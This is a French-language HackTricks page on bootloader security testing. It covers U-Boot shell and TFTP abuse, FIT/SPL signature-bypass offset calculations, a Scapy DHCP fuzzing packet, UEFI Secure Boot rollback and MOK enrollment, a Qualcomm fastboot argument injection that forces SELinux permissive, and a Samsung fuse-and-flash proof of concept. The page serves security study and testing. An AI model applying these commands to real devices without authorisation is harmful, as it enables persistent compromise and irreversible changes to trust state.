# <span class="translation-source-anchor" id="bootloader-testing"></span>Tests du bootloader

{{#include ../../banners/hacktricks-training.md}}

Les étapes suivantes sont recommandées pour modifier les configurations de démarrage des appareils et tester les bootloaders tels que U-Boot et les chargeurs de classe UEFI. L’objectif est d’obtenir l’exécution de code dès les premières étapes, d’évaluer les protections contre les signatures et les retours en arrière, et d’exploiter les voies de récupération ou de démarrage réseau.

Voir aussi : contournement du démarrage sécurisé MediaTek par modification de bl2_ext :

{{#ref}}
android-mediatek-secure-boot-bl2_ext-bypass-el3.md
{{#endref}}

## <span class="translation-source-anchor" id="u-boot-quick-wins-and-environment-abuse"></span>Astuces rapides pour U-Boot et exploitation de l’environnement

1. Accéder à l’interpréteur de commandes
   - Pendant le démarrage, appuyez sur une touche d’interruption connue (souvent n’importe quelle touche, 0, espace ou une séquence « magique » propre à la carte) avant l’exécution de `bootcmd` pour accéder à l’invite U-Boot.<sup>[[1]](#references)</sup>

2. Inspecter l’état de démarrage et les variables
   - Commandes utiles :
     - `printenv` (afficher l’environnement)
     - `bdinfo` (informations sur la carte et adresses mémoire)
     - `help bootm; help booti; help bootz` (méthodes de démarrage du noyau prises en charge)
     - `help ext4load; help fatload; help tftpboot` (chargeurs disponibles)

3. Modifier les arguments de démarrage pour obtenir un shell root
   - Ajoutez `init=/bin/sh` pour que le noyau ouvre un shell au lieu de lancer le processus init habituel :
     ```
     # printenv
     # setenv bootargs 'console=ttyS0,115200 root=/dev/mtdblock3 rootfstype=<fstype> init=/bin/sh'
     # saveenv
     # boot    # or: run bootcmd
     ```

4. Démarrer depuis votre serveur TFTP
   - Configurez le réseau et récupérez un noyau ou une image FIT depuis le réseau local :
     ```
     # setenv ipaddr 192.168.2.2      # device IP
     # setenv serverip 192.168.2.1    # TFTP server IP
     # saveenv; reset
     # ping ${serverip}
     # tftpboot ${loadaddr} zImage           # kernel
     # tftpboot ${fdt_addr_r} devicetree.dtb # DTB
     # setenv bootargs "${bootargs} init=/bin/sh"
     # booti ${loadaddr} - ${fdt_addr_r}
     ```

5. Rendre les modifications persistantes via l’environnement
   - Si le stockage de l’environnement n’est pas protégé en écriture, vous pouvez rendre le contrôle persistant :
     ```
     # setenv bootcmd 'tftpboot ${loadaddr} fit.itb; bootm ${loadaddr}'
     # saveenv
     ```
   - Recherchez des variables telles que `bootcount`, `bootlimit`, `altbootcmd`, `boot_targets` qui influencent les voies de repli. Des valeurs mal configurées peuvent permettre d’accéder à plusieurs reprises au shell en interrompant le démarrage.

6. Vérifier les fonctionnalités de débogage ou non sécurisées
   - Recherchez : `bootdelay` > 0, `autoboot` désactivé, des commandes `usb start; fatload usb 0:1 ...` sans restriction, la possibilité d’utiliser `loady`/`loads` via une liaison série, `env import` depuis un support non fiable, ainsi que des noyaux ou des disques RAM chargés sans vérification de signature.

7. Tests des images et de la vérification U-Boot
   - Si la plateforme prétend prendre en charge le démarrage sécurisé ou vérifié avec des images FIT, essayez des images non signées et modifiées :
     ```
     # tftpboot ${loadaddr} fit-unsigned.itb; bootm ${loadaddr}     # should FAIL if FIT sig enforced
     # tftpboot ${loadaddr} fit-signed-badhash.itb; bootm ${loadaddr} # should FAIL
     # tftpboot ${loadaddr} fit-signed.itb; bootm ${loadaddr}        # should only boot if key trusted
     ```
   - L’absence de `CONFIG_FIT_SIGNATURE`/`CONFIG_(SPL_)FIT_SIGNATURE` ou un comportement hérité de type `verify=n` permet souvent de démarrer des charges utiles arbitraires.
   - Ne vous arrêtez pas à un simple résultat autorisé/refusé : des recherches récentes sur FIT ont montré que le processus de vérification lui-même peut constituer une surface d’attaque avant authentification. Testez négativement les données FIT stockées à l’extérieur (`data-offset`, `data-position`, `data-size`), la sélection de configuration signée, les `loadables` et la gestion des overlays / `extra-conf`.
   - Si vous disposez d’un arbre source correspondant, `test/vboot/vboot_test.sh` permet de reproduire rapidement le comportement de vérification FIT dans le bac à sable U-Boot avant de tester sur du matériel réel.<sup>[[10]](#references)</sup>

8. Standard Boot (`bootstd`), `extlinux` et les flux de démarrage par script
   - Dans les versions modernes d’U-Boot, `bootcmd` n’est souvent qu’un wrapper autour de Standard Boot. Les supports inscriptibles, PXE ou la mémoire flash SPI peuvent donc devenir la véritable frontière de confiance, même si l’environnement visible semble inoffensif.
   - La méthode de démarrage `extlinux` recherche `extlinux/extlinux.conf` sous `/` et `/boot` ; la méthode par script recherche d’abord `boot.scr.uimg`, puis `boot.scr`. Pour un démarrage réseau, le nom du fichier de script peut provenir de `boot_script_dhcp`.
   - Commandes utiles pour le triage :
     ```
     # bootflow scan -l
     # bootflow list
     # bootflow select 0; bootflow info -d
     # bootmeth list
     # bootmeth order "extlinux script pxe"
     ```
   - Scénarios d’abus à tester : support USB/SD contrôlé par un attaquant et prioritaire dans `boot_targets`, fichier `/boot/extlinux/extlinux.conf` inscriptible, serveur TFTP malveillant fournissant `boot.scr`, ou exécution de script depuis une mémoire SPI via `script_offset_f`.
   - Si la plateforme s’appuie sur la vérification FIT, assurez-vous que les configurations sont signées au niveau de la configuration, et pas seulement image par image ; `required-mode=all` est plus strict que l’acceptation d’une seule clé requise.

### <span class="translation-source-anchor" id="spl-external-fit-data-copied-before-verification"></span>Données FIT externes copiées par SPL avant vérification

Pour le chargement FIT par SPL, une signature de configuration intacte ne garantit pas l’innocuité des métadonnées de charge utile externes. U-Boot exclut `data-position`, `data-offset` et `data-size` des propriétés de configuration signées. Dans les chemins `load_simple_fit()` concernés, SPL déduit un décalage source et une longueur de copie à partir de ces champs, puis appelle `info->read()` **avant** de vérifier le hachage de l’image. Un fichier FIT conçu à cet effet sur un support de démarrage inscriptible peut donc écraser la RAM sans falsifier de signature. La propriété signée `load` fixe normalement la destination ; déterminez donc d’abord si une copie trop volumineuse peut atteindre la pile ou d’autres données de contrôle depuis cette adresse.<sup>[[15]](#references)[[16]](#references)</sup>

Suivez le chargeur réel de la carte et sa carte mémoire au lieu de supposer qu’il s’agit d’une lecture depuis la mémoire flash : le chargeur RAM présenté a atteint `spl_ram_load_read()` et `memcpy()`. Au point d’appel, relevez `fit_offset` et toute adresse de base FIT ajoutée par le lecteur, la longueur de bloc du chargeur (`spl_get_bl_len(info)`), tout alignement propre à la branche, le `read_offset` et la `size` de transfert obtenus, la destination `src_ptr` ainsi que l’emplacement de l’adresse de retour sauvegardée. Vérifiez qu’une région source contiguë et mappée couvre la distance de copie requise, qu’elle chevauche la destination et si les octets à la position source peuvent fournir un pointeur vers des données FIT contrôlées par l’attaquant. La [technique générique de remplacement partiel d’une adresse de retour](../../binary-exploitation/stack-overflow/ret2win/) s’applique si un pointeur complet ne peut pas respecter les contraintes d’alignement du chargeur.<sup>[[16]](#references)</sup>

Dans la version de test 32 bits AST2600 des chercheurs, `src_ptr` valait `0x80001000` et l’adresse de retour sauvegardée de `memcpy` se trouvait à `0x902ffe24`. Ils ont utilisé une version amont modifiée avec les fonctions d’aide d’OpenBMC pour le placement et l’alignement de la pile : le lecteur RAM ajoutait une base FIT de `0x10000`, et ces fonctions arrondissaient le décalage source à l’inférieur selon `ARCH_DMA_MINALIGN` (64 octets). Un pointeur little-endian utile à `0x902fffe4` et une copie s’arrêtant un octet trop tôt n’ont modifié que les trois octets de poids faible de l’adresse de retour sauvegardée, en préservant son octet de poids fort nul connu. Le chargeur RAM amont utilise plutôt une longueur de bloc d’un octet ; cet alignement sur 64 octets et cette méthode de remplacement partiel ne sont donc pas des exigences générales de SPL. Redéduisez les adresses, la longueur de bloc du chargeur et l’étendue de la copie pour chaque version. Dans le calcul original ci-dessous, `fit_offset` désigne l’ajout effectif de la base FIT par le lecteur RAM, et pas nécessairement l’argument transmis à `load_simple_fit()`.<sup>[[16]](#references)</sup>

```text
distance      = saved_return_slot - destination = 0x102fee24
data-position = pointer_slot - distance - fit_offset = 0x7fff11c0
data-size     = distance + 3 = 0x102fee27
```

La correction en amont limite à la fois la taille des `data-size` brutes et la taille du transfert **alignée sur les blocs** avant `info->read()`. Son chemin de superposition transmet la capacité réelle du tampon, tandis que les autres appelants utilisent `CONFIG_SYS_BOOTM_LEN`, qui n'est qu'une limite supérieure approximative et ne garantit pas que la destination dispose d'autant de mémoire libre. Lors de l'évaluation d'une version dérivée d'un fournisseur, vérifiez la présence de ces contrôles et comparez la plage de copie autorisée à la pile SPL réelle de la carte et aux régions réservées.<sup>[[15]](#references)[[16]](#references)</sup>

## <span class="translation-source-anchor" id="network-boot-surface-dhcppxe-and-rogue-servers"></span>Surface d'attaque du démarrage réseau (DHCP/PXE) et serveurs malveillants

9. Fuzzing des paramètres PXE/DHCP
   - La gestion BOOTP/DHCP historique d'U-Boot a connu des problèmes de sécurité mémoire. Par exemple, CVE‑2024‑42040 décrit une divulgation de mémoire via des réponses DHCP conçues pour fuiter sur le réseau des octets de la mémoire d'U-Boot.<sup>[[4]](#references)</sup> Soumettez les chemins de code DHCP/PXE à des valeurs excessivement longues ou limites (nom de fichier d'amorçage de l'option 67, options du fournisseur, champs file/servername) et surveillez les blocages et les fuites.
   - Extrait Scapy minimal pour mettre à l'épreuve les paramètres d'amorçage pendant un démarrage réseau :
     ```python
     from scapy.all import *
     offer = (Ether(dst='ff:ff:ff:ff:ff:ff')/
              IP(src='192.168.2.1', dst='255.255.255.255')/
              UDP(sport=67, dport=68)/
              BOOTP(op=2, yiaddr='192.168.2.2', siaddr='192.168.2.1', chaddr=b'\xaa\xbb\xcc\xdd\xee\xff')/
              DHCP(options=[('message-type','offer'),
                            ('server_id','192.168.2.1'),
                            # Intentionally oversized and strange values
                            ('bootfile_name','A'*300),
                            ('vendor_class_id','B'*240),
                            'end']))
     sendp(offer, iface='eth0', loop=1, inter=0.2)
     ```
   - Vérifiez également si les champs de nom de fichier PXE sont transmis sans assainissement à la logique du shell/chargeur lorsqu'ils sont utilisés par des scripts de provisionnement côté système d'exploitation.

10. Tests d'injection de commandes via un serveur DHCP malveillant
   - Configurez un service DHCP/PXE malveillant et essayez d'injecter des caractères dans les champs de nom de fichier ou d'options afin d'atteindre les interpréteurs de commandes aux étapes ultérieures de la chaîne de démarrage. L'auxiliaire DHCP de Metasploit, `dnsmasq` ou des scripts Scapy personnalisés conviennent bien. Veillez d'abord à isoler le réseau de laboratoire.

## <span class="translation-source-anchor" id="soc-rom-recovery-modes-that-override-normal-boot"></span>Modes de récupération de la ROM du SoC qui remplacent le démarrage normal

De nombreux SoC proposent un mode « chargeur » BootROM qui accepte du code via USB/UART même lorsque les images flash sont invalides. Si les fusibles de démarrage sécurisé ne sont pas programmés, cela peut permettre une exécution de code arbitraire très tôt dans la chaîne.

- NXP i.MX (mode de téléchargement série)
  - Outils : `uuu` (mfgtools3) ou `imx-usb-loader`.
  - Exemple : `imx-usb-loader u-boot.imx` pour charger et exécuter un U-Boot personnalisé depuis la RAM.
- Allwinner (FEL)
  - Outil : `sunxi-fel`.
  - Exemple : `sunxi-fel -v uboot u-boot-sunxi-with-spl.bin` ou `sunxi-fel write 0x4A000000 u-boot-sunxi-with-spl.bin; sunxi-fel exe 0x4A000000`.
- Rockchip (MaskROM)
  - Outil : `rkdeveloptool`.
  - Exemple : `rkdeveloptool db loader.bin; rkdeveloptool ul u-boot.bin` pour charger un chargeur et téléverser un U-Boot personnalisé.

Vérifiez si les eFuses/OTP du démarrage sécurisé de l'appareil sont programmés. Si ce n'est pas le cas, les modes de téléchargement BootROM contournent souvent toute vérification de niveau supérieur (U-Boot, noyau, système de fichiers racine) en exécutant directement votre charge utile de première étape depuis la SRAM/DRAM.

## <span class="translation-source-anchor" id="uefipc-class-bootloaders-quick-checks"></span>Chargeurs d’amorçage UEFI/de classe PC : vérifications rapides

11. Altération de l’ESP, retour à une version antérieure et tests d’inscription de clés
   - Montez la partition système EFI (ESP) et recherchez les composants du chargeur : `EFI/Microsoft/Boot/bootmgfw.efi`, `EFI/BOOT/BOOTX64.efi`, `EFI/ubuntu/shimx64.efi`, `grubx64.efi`, chemins des logos du fabricant.
   - Récupérez l’état de Secure Boot et les bases de données de clés depuis le système d’exploitation, si possible :
     ```bash
     mokutil --sb-state
     efi-readvar -v PK
     efi-readvar -v KEK
     efi-readvar -v db
     efi-readvar -v dbx
     ```
   - Si la plateforme est en mode Setup, accepte l’inscription de clés sans authentification ou est livrée avec une clé de plateforme (PK) de test/par défaut (classe PKfail), un administrateur local ou un attaquant ayant un accès physique peut inscrire sa propre KEK/db et conserver l’apparence d’un Secure Boot « activé » tout en démarrant des binaires EFI arbitraires.<sup>[[3]](#references)</sup>
   - Essayez de démarrer avec des composants d’amorçage signés rétrogradés ou connus comme vulnérables si les révocations de Secure Boot (dbx) ne sont pas à jour. Si la plateforme fait toujours confiance à d’anciens shims/gestionnaires d’amorçage, vous pouvez souvent charger votre propre noyau ou `grub.cfg` depuis l’ESP pour assurer la persistance.
   - Sous Windows, des hôtes corrigés peuvent toujours accepter des gestionnaires d’amorçage signés vulnérables si le signataire `Microsoft Windows Production PCA 2011` est toujours absent de la `dbx` du microprogramme, comme observé avec BlackX.<sup>[[13]](#references)[[14]](#references)</sup> Un contournement de type Baton Drop peut inscrire un MOK appartenant à l’attaquant ; un shim légitime peut alors charger, lors des démarrages suivants, une charge utile EFI signée par cette clé.<sup>[[12]](#references)[[13]](#references)</sup> La révocation ultérieure de l’ancien signataire Windows ne supprime pas le MOK inscrit, de sorte que la voie basée sur le shim peut persister si ce shim reste approuvé.<sup>[[12]](#references)</sup>
   - Avant de tester cette voie de retour arrière sur une machine UEFI autorisée, vérifiez **l’état effectif des révocations du microprogramme**, et pas seulement l’historique des mises à jour Windows.<sup>[[13]](#references)[[14]](#references)</sup> Microsoft fournit cette vérification PowerShell en lecture seule avec élévation de privilèges pour le signataire de 2011 dans `dbx` :<sup>[[14]](#references)</sup>
     ```powershell
     [System.Text.Encoding]::ASCII.GetString((Get-SecureBootUEFI dbx).Bytes) -match 'Microsoft Windows Production PCA 2011'
     ```
     `False` n’est qu’un indice : confirmez la révocation du composant d’amorçage signé concerné et des autres révocations dans un laboratoire où la récupération est possible.<sup>[[12]](#references)[[14]](#references)</sup> Une mise à jour du Registre en attente ou un certificat de signature expiré n’équivaut pas à une révocation `dbx` effectuée.<sup>[[13]](#references)[[14]](#references)</sup>

12. Tests de révocation de shim/SBAT/dbx obsolètes
   - D’anciens shims signés par Microsoft et des variantes de fabricants peuvent encore servir de voie de bootkit de type BYOVD si les révocations sont obsolètes. Dans un laboratoire isolé, placez un shim historiquement vulnérable sur l’ESP et tentez de chaîner votre propre `grubx64.efi` ou noyau.<sup>[[11]](#references)</sup>
   - Triage rapide :
     ```bash
     sbverify --list shimx64.efi
     objdump -s -j .sbat shimx64.efi | less
     efibootmgr -v
     ```
   - Si le shim s’exécute encore alors qu’il figure sur la liste de révocation, le microprogramme ou le système d’exploitation dispose de mises à jour `dbx` obsolètes, ou fait confiance à un chargeur dérivé qui n’a jamais hérité des protections SBAT en amont.

13. Bugs d’analyse des logos de démarrage (classe LogoFAIL)
   - Plusieurs microprogrammes OEM/IBV étaient vulnérables à des failles d’analyse d’images dans le DXE, qui traite les logos de démarrage. Si un attaquant peut placer une image spécialement conçue sur l’ESP, dans un chemin propre au fabricant (p. ex. `\EFI\<vendor>\logo\*.bmp`), puis redémarrer, l’exécution de code au tout début du démarrage peut être possible même si Secure Boot est activé. Vérifiez si la plateforme accepte les logos fournis par l’utilisateur et si ces chemins sont accessibles en écriture depuis le système d’exploitation.<sup>[[2]](#references)</sup>


## <span class="translation-source-anchor" id="androidqualcomm-abl--gbl-android-16-trust-gaps"></span>Lacunes de confiance d’Android/Qualcomm ABL + GBL (Android 16)

Sur les appareils Android 16 qui utilisent l’ABL de Qualcomm pour charger la **Generic Bootloader Library (GBL)**, vérifiez si l’ABL **authentifie** l’application UEFI qu’il charge depuis la partition `efisp`. Si l’ABL vérifie uniquement la **présence** d’une application UEFI et n’en vérifie pas les signatures, une primitive d’écriture sur `efisp` permet une **exécution de code non signé avant le démarrage du système d’exploitation** .<sup>[[6]](#references)[[7]](#references)</sup>

Vérifications pratiques et voies d’exploitation :

- **primitive d’écriture efisp** : Il vous faut un moyen d’écrire une application UEFI personnalisée dans `efisp` (service racine/à privilèges élevés, bogue dans une application OEM, chemin de récupération/fastboot). Sans cela, la faille de chargement GBL n’est pas directement exploitable.<sup>[[6]](#references)</sup>
- **injection d’arguments fastboot OEM** (bogue ABL) : certaines versions acceptent des jetons supplémentaires dans `fastboot oem set-gpu-preemption` et les ajoutent à la ligne de commande du noyau. Cela peut servir à imposer un SELinux permissif, permettant l’écriture dans des partitions protégées :
  ```bash
  fastboot oem set-gpu-preemption 0 androidboot.selinux=permissive
  ```
  Si l’appareil est corrigé, la commande devrait rejeter les arguments supplémentaires.<sup>[[5]](#references)[[6]](#references)</sup>
- **Déverrouillage du chargeur d’amorçage au moyen d’indicateurs persistants** : une charge utile au stade de l’amorçage peut modifier les indicateurs persistants de déverrouillage (p. ex. `is_unlocked=1`, `is_unlocked_critical=1`) afin de simuler `fastboot oem unlock` sans passer par les contrôles d’approbation ou le serveur OEM. Ce changement d’état est durable après le prochain redémarrage.<sup>[[6]](#references)</sup>

Notes de défense et de triage :

- Vérifiez si ABL vérifie la signature de la charge utile GBL/UEFI provenant de `efisp`. Si ce n’est pas le cas, considérez `efisp` comme une surface de persistance à haut risque.
- Vérifiez si les gestionnaires fastboot OEM d’ABL ont été corrigés pour **valider le nombre d’arguments** et rejeter les jetons supplémentaires.<sup>[[8]](#references)[[9]](#references)</sup>

## <span class="translation-source-anchor" id="samsung-s-lk-compressed-download-callback-overwrite-and-key2-fusing"></span>Écrasement du callback de téléchargement compressé de Samsung S-LK et programmation du fusible KEY2

La preuve de concept S-LK met en œuvre ce chemin USB local pour les Exynos `s5e8825` et `s5e9925` ; le nom du modèle ne suffit pas à établir la compatibilité.<sup>[[17]](#references)</sup> Elle met en place un chargeur via le protocole de téléchargement Odin, fait progresser la sortie du téléchargement compressé jusqu’à ce que le callback de réponse USB soit accessible, puis remplace ce callback par un pointeur vers le code chargé.<sup>[[19]](#references)</sup> Son résolveur déduit le callback, la disposition du tampon, les routines d’E/S par blocs et le mappage exécutable à partir de l’image LK fournie, et rejette les dispositions inattendues, mais ne peut pas confirmer que l’appareil exécute cette même image.<sup>[[18]](#references)</sup> Contrairement à un chemin de téléchargement BootROM dont les fusibles ne sont pas programmés, cette méthode obtient d’abord l’exécution de code dans le chargeur d’amorçage en cours d’exécution, puis modifie son état de confiance.<sup>[[19]](#references)[[21]](#references)</sup>

Utilisez une archive de chargeur d’amorçage d’origine correspondante et le PIT de l’appareil, avec le matériel de signature attendu par `sign_bl.py`.<sup>[[20]](#references)</sup> Le signataire vérifie l’identité du produit BL/PIT et les tailles des partitions avant d’écrire les sorties resignées.<sup>[[20]](#references)</sup> Compilez avec Cargo le resignataire Android en Rust du dépôt avant d’utiliser le processus de signature.<sup>[[17]](#references)</sup> Le script de compilation appelle le résolveur de décalages et regroupe le chargeur d’amorçage et le PIT pour son chargeur ; ne réutilisez pas les décalages ni un paquet provenant d’une autre compilation.<sup>[[22]](#references)</sup> Avec un accès libusb au téléphone en mode Odin, la procédure documentée est la suivante :<sup>[[17]](#references)</sup>

```bash
python3 -m pip install -r requirements.txt
./sign_bl.py --soc s5e8825 BL.tar.md5 device.pit
./build_loader.sh --soc s5e8825 BL_RESIGNED.tar.md5 device_RESIGNED.pit
./flash_and_fuse.py --soc s5e8825
```

Le chargeur valide le paquet et les mappages PIT, appelle le service OTP pour écrire et activer KEY2 de Secure Boot, puis flashe les images du chargeur d’amorçage et le PIT au moyen des routines d’E/S par blocs LK, avec vérification des hachages après lecture.<sup>[[21]](#references)</sup> **L’opération de programmation du fusible précède le flashage** : une erreur ultérieure lors du flashage peut modifier l’état de confiance sans qu’un ensemble complet d’images correspondantes soit installé.<sup>[[21]](#references)</sup> Considérez cette opération comme une opération de chaîne d’amorçage dont la possibilité de récupération est sensible, et non comme une méthode de déverrouillage à usage général pour d’autres plateformes Samsung.<sup>[[17]](#references)[[21]](#references)</sup>

## <span class="translation-source-anchor" id="hardware-caution"></span>Précautions matérielles

Faites preuve de prudence lors des interventions sur la mémoire flash SPI/NAND pendant l’amorçage précoce (par exemple, la mise à la masse de broches pour contourner les lectures) et consultez toujours la fiche technique de la mémoire flash. Des courts-circuits au mauvais moment peuvent endommager l’appareil ou le programmateur.

## <span class="translation-source-anchor" id="notes-and-additional-tips"></span>Remarques et conseils supplémentaires

- Essayez `env export -t ${loadaddr}` et `env import -t ${loadaddr}` pour transférer des blocs d’environnement entre la RAM et le stockage ; certaines plateformes permettent d’importer un environnement depuis un support amovible sans authentification.
- Pour assurer la persistance sur les systèmes basés sur Linux qui démarrent via `extlinux.conf`, il suffit souvent de modifier la ligne `APPEND` (pour injecter `init=/bin/sh` ou `rd.break`) sur la partition d’amorçage lorsqu’aucune vérification de signature n’est appliquée.
- Si la cible utilise des mises à jour à double emplacement / A/B, consultez les techniques anti-retour arrière et de désynchronisation des emplacements dans la [présentation de l’analyse du firmware](README.md) afin de ne pas passer à côté de failles de confiance propres au programme de mise à jour, en dehors du chargeur d’amorçage lui-même.
- Si l’espace utilisateur fournit `fw_printenv/fw_setenv`, vérifiez que `/etc/fw_env.config` correspond au stockage réel de l’environnement. Des décalages mal configurés permettent de lire ou d’écrire dans la mauvaise région MTD.

## <span class="translation-source-anchor" id="references"></span>Références

- [1] [Méthodologie de test de sécurité du firmware](https://scriptingxss.gitbook.io/firmware-security-testing-methodology/)
- [2] [À la découverte de LogoFAIL : les dangers de l’analyse d’images au démarrage du système](https://www.binarly.io/blog/finding-logofail-the-dangers-of-image-parsing-during-system-boot)
- [3] [PKfail : des clés de plateforme non fiables compromettent Secure Boot dans l’écosystème UEFI](https://www.binarly.io/blog/pkfail-untrusted-platform-keys-undermine-secure-boot-on-uefi-ecosystem)
- [4] [Détails de CVE-2024-42040](https://nvd.nist.gov/vuln/detail/CVE-2024-42040)
- [5] [Pris de vitesse : déverrouiller Xiaomi à l’aide de deux chaînes non assainies](https://bestwing.me/preempted-unlocking-xiaomi-via-two-unsanitized-strings.html)
- [6] [L’exploit du GBL du Qualcomm Snapdragon 8 Elite permet aux attaquants de déverrouiller les chargeurs d’amorçage](https://www.androidauthority.com/qualcomm-snapdragon-8-elite-gbl-exploit-bootloader-unlock-3648651/)
- [7] [Architecture du chargeur d’amorçage générique (GBL)](https://source.android.com/docs/core/architecture/bootloader/generic-bootloader)
- [8] [QcomModulePkg : corriger la propagation d’entrées non fiables dans la ligne de commande du noyau](https://git.codelinaro.org/clo/la/abl/tianocore/edk2/-/commit/f09c2fe3d6c42660587460e31be50c18c8c777ab)
- [9] [QcomModulePkg : ajouter une vérification pour la commande set-hw-fence-value](https://git.codelinaro.org/clo/la/abl/tianocore/edk2/-/commit/78297e8cfe091fc59c42fc33d3490e2008910fe2)
- [10] [Inapte au démarrage : contourner la vérification des signatures FIT d’U-Boot](https://www.binarly.io/blog/unfit-to-boot-breaking-u-boots-fit-signature-verification)
- [11] [Note de vulnérabilité VU#616257 - Les chargeurs d’amorçage shim UEFI signés par Microsoft sont vulnérables au contournement de Secure Boot](https://kb.cert.org/vuls/id/616257)
- [12] [Bootkit UEFI BlackLotus : le mythe confirmé](https://www.welivesecurity.com/2023/03/01/blacklotus-uefi-bootkit-myth-confirmed/)
- [13] [BlackX : un bootkit UEFI semblable à BlackLotus](https://securelist.com/uefi-bootkit-blackx/121539/)
- [14] [Comment gérer les révocations de Windows Boot Manager lors des modifications de Secure Boot](https://support.microsoft.com/en-us/servicing/os/windows/2023/03/how-to-manage-the-windows-boot-manager-revocations-for-secure-boot-changes-associated-with-cve-2023)
- [15] [Correctif U-Boot : vérifier la taille des données externes avant de les lire](https://github.com/u-boot/u-boot/commit/8f71d7170f5c3abadee45683e35ae6d925b6d417)
- [16] [Avantages cachés : contourner la vérification des signatures dans U-Boot SPL](https://www.binarly.io/blog/signature-verification-bypass-in-u-boot-spl)
- [17] [SVE-2026-3546 : chargement de code non signé pour S-LK](https://github.com/Gabriel2392/SVE-2026-3546)
- [18] [Résolveur des décalages de plateforme S-LK](https://github.com/Gabriel2392/SVE-2026-3546/blob/master/resolve.py)
- [19] [Chargeur Odin et pilote de fusibles S-LK](https://github.com/Gabriel2392/SVE-2026-3546/blob/master/flash_and_fuse.py)
- [20] [Flux de signature du chargeur d’amorçage et du PIT S-LK](https://github.com/Gabriel2392/SVE-2026-3546/blob/master/sign_bl.py)
- [21] [Charge utile du chargeur S-LK](https://github.com/Gabriel2392/SVE-2026-3546/blob/master/loader/payload.c)
- [22] [Script de compilation du chargeur S-LK](https://github.com/Gabriel2392/SVE-2026-3546/blob/master/build_loader.sh)
